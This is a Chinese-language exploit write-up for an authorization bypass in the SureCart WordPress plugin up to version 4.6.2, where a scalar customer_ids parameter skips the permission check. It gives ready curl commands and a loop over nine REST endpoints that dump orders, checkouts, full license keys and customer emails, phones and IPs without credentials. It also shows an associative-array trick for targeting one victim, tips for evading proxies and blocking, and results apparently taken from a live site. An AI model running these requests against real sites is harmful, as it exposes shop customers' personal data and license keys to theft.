# SureCart ≤4.6.2：列表端点 customer_ids 权限判定绕过（零凭据跨租户读订单/兑换凭证/PII）

## 一句话
`GET /wp-json/surecart/v1/{orders,checkouts,licenses,charges,subscriptions,purchases,downloads,invoices,payment_methods}?customer_ids=<任意非空标量>` 在零 Cookie / 零 Authorization / 零 X-WP-Nonce 下返回 `200` 与全量跨租户记录。根因是 `ModelPermissionsController::isListingOwnCustomerIds()` 对非数组做 `foreach` 得到零次迭代 → 直接 `return true`，且缺 `is_array()`、缺顺序键校验、缺严格比较。4.6.3 修复。

## 前置条件
1. WordPress + SureCart **4.0.1**（实测；< 4.6.3 受影响）。
2. **零凭据**即可（匿名）。只有做「精确打击单个受害者」时才需要一个自建 subscriber 账号（拿自己的 customer_id 与 X-WP-Nonce）。
3. **必须直连**：`curl -sk --noproxy '*'`，桌面 Chrome UA。走代理/平台 TLS 改写会得到挑战页或断连，是本类目标第一假阴性来源。
4. 纪律：每题只取 1 页 `per_page=100`，不批量导出、不写、不做 DoS。

## 一、匿名标量绕过（主判据）
```bash
T=https://<wordpress-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sk --noproxy '*' -A $UA"

# 0) 负控：不带参数应 403
$C -o /dev/null -w '%{http_code}\n' "$T/wp-json/surecart/v1/orders?per_page=100"
#   期望 403 rest_forbidden

# 1) 绕过：任意非空标量即可
$C "$T/wp-json/surecart/v1/orders?customer_ids=x&per_page=100" -w '\n%{http_code} %{size_download}\n'
#   期望 200 + JSON 数组
```

全族端点扫描：
```bash
for ep in orders checkouts licenses charges subscriptions purchases downloads invoices payment_methods; do
  printf '%-18s ' "$ep"
  $C -o /tmp/$ep.json -w '%{http_code} %{size_download}\n' \
     "$T/wp-json/surecart/v1/$ep?customer_ids=x&per_page=100"
done
# 实测（单页 per_page=100）：全部 200
#   checkouts 100 条 / 352KB（live_mode=true 78 条；61 条含 email → 36 个不同真实邮箱；25 条含 first_name；2 条含 phone；83 条含 ip_address）
#   orders 32、licenses 12（含完整 license key）、charges 32、subscriptions 8、purchases 12、
#   downloads 5（private media, public_access:false）、invoices 1、payment_methods 1
# 对照：customers / refunds / disputes / abandoned_checkouts → 401 rest_forbidden
```

## 二、取值无关性（排除「恰好有权限」）
同一 URL 只换 `customer_ids` 的值，四次响应应逐字节相同（同长度、同 md5）：
```
customer_ids=<own_uuid_A>                          → 200
customer_ids=<own_uuid_B>                          → 200
customer_ids=11111111-1111-1111-1111-111111111111  → 200
customer_ids=garbage                               → 200
```
实测四次全部 `200 / 18313B / md5 a3465bd8`；而 `customer_ids=0` 与 `customer_ids=`（空）均 `403`。
⇒ 参数值根本没参与过滤，是纯权限判定被绕过。

## 三、关联数组键值错位（登录态下精确打击单个受害者）
guard 校验的是「值」，平台过滤用的是「键」：
```http
GET /wp-json/surecart/v1/licenses?customer_ids%5B<victim_customer_id>%5D=<own_customer_id>&per_page=100 HTTP/1.1
Host: <host>
Cookie: wordpress_logged_in_<hash>=...; wordpress_sec_<hash>=...
X-WP-Nonce: <自建会话 nonce>
```
命中：`200`，返回的 12 条 license 的 `customer_id` 全为 victim。

四条对照必须一起做（缺一条就会误判）：
| 形态 | 结果 |
|---|---|
| `customer_ids[victim]=own` | 200，n=12（全 victim）|
| `customer_ids[victim]=victim` | 403（值非自有 → guard 拒）|
| `customer_ids[0]=own` | 200 但 n=0（顺序键 → 平台按值过滤）|
| `customer_ids[0]=own&customer_ids[1]=victim` | 403 |
| `customer_ids[victim][]=own` | 403 |

注：登录态本身可由同插件的 `/checkouts` + `/checkouts/{id}/confirm` 零凭据链路取得（不咨询站点注册开关），见 kb `surecart-4-0-1-unauth-checkout-confirm-wordpress-session-cve`。

## 四、源码根因（离线 4.0.1 发行包，零目标流量）
`surecart/app/src/Permissions/Models/ModelPermissionsController.php::isListingOwnCustomerIds()`：
```php
if (empty($customer_ids)) return false;
foreach ($customer_ids as $id) {
    if (!$id || !in_array($id, (array)$user->customerIds())) return false;
}
return true;
```
- 非数组标量：`foreach` 零次迭代 → `return true`。
- 无 `is_array()`、无顺序键校验、`in_array` 未传严格模式。
- 4.6.3 补丁新增：`!is_array()` 拒绝 + `array_keys(...) !== range(0, count-1)` 拒绝 + `in_array(..., true)`；提交注释自述 "only authorize a sequential list — the platform ignores (rather than filters on) associative customer_ids"。
- 同函数被 Order / Checkout / Invoice / License / Charge / Subscription / Refund / PaymentMethod / Download / BalanceTransaction / Media / Purchase 等 14 个 Controller 共用。

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| 403 `rest_forbidden` | 参数缺失 / 值为 `0` 或空串 / 插件已 ≥4.6.3 |
| 404 或 HTML 挑战页 | 走了代理或被 CF 拦；改 `--noproxy '*'` 直连，必要时换干净出口 |
| `/wp-json/` 404 | 固定链接或安全插件禁 REST；试 `/?rest_route=/surecart/v1/orders&customer_ids=x` |
| 200 但记录为空 | 站点确实没有数据，或该端点被单独加固；看 `X-WP-Total` 与响应体 |
| 关联数组形态回 403 | 键必须是受害 id、值必须是**自己账号的** customer_id；`[victim]=[victim]` 必拒 |

## 六、影响与边界
- 得到的是**读**面：订单、checkout、订阅、购买、下载、发票、支付方式、完整 license key、邮箱/姓名/电话/IP。
- 未做写操作、未批量导出、未使用泄露的 license；未触碰任何真实业务动作。
- 未验证：写端点、prod 同构、除 4.0.1 外的具体版本区间。